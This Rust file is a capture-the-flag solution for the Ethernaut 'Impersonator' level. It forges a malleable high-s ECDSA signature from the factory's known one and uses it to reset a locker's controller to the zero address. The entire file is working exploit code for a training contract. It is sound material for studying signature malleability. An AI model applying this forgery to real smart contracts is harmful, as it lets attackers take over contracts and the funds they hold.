//! Ethernaut 32 — Impersonator.
//!
//! Goal: leave the first lock without a controller.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/Impersonator.sol

use alloy::{
    primitives::{Address, B256, U256},
    signers::Signature,
};
use async_trait::async_trait;
use ctf::Actor;
use ctf::ethereum::ethernaut::lvl32_impersonator::*;

/// The secp256k1 curve order.
const CURVE_ORDER: U256 = U256::from_limbs([
    0xBFD25E8CD0364141,
    0xBAAEDCE6AF48A03B,
    0xFFFFFFFFFFFFFFFE,
    0xFFFFFFFFFFFFFFFF,
]);

/// The signature the public factory installs the first controller with,
/// as decimal (r, s); its recovery id is one of 27 and 28.
fn factory_signature() -> (U256, U256) {
    (
        "11397568185806560130291530949248708355673262872727946990834312389557386886033"
            .parse()
            .expect("factory r parses"),
        "54405834204020870944342294544757609285398723182661749830189277079337680158706"
            .parse()
            .expect("factory s parses"),
    )
}

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let factory = Impersonator::new(target.address, provider.clone());
        let locker = ECLocker::new(
            factory.lockers(U256::ZERO).call().await?,
            provider.clone(),
        );
        let controller = locker.controller().call().await?;
        let hash: B256 = locker.msgHash().call().await?;
        let (factory_r, factory_s) = factory_signature();

        // Both forms of the installing signature recover the controller.
        // The lock recorded it as raw bytes, so the (r, s, v) triple it
        // checks against is unused for the other form.
        let low = Signature::new(factory_r, factory_s, false)
            .recover_address_from_prehash(&hash);
        let high = Signature::new(factory_r, factory_s, true)
            .recover_address_from_prehash(&hash);
        let v = match (&low, &high) {
            (Ok(found), Err(_)) if *found == controller => 28u8,
            (Err(_), Ok(found)) if *found == controller => 27u8,
            _ => eyre::bail!(
                "the factory signature does not recover the controller"
            ),
        };
        let other_s = CURVE_ORDER - factory_s;

        locker
            .changeController(
                v,
                factory_r.into(),
                other_s.into(),
                Address::ZERO,
            )
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
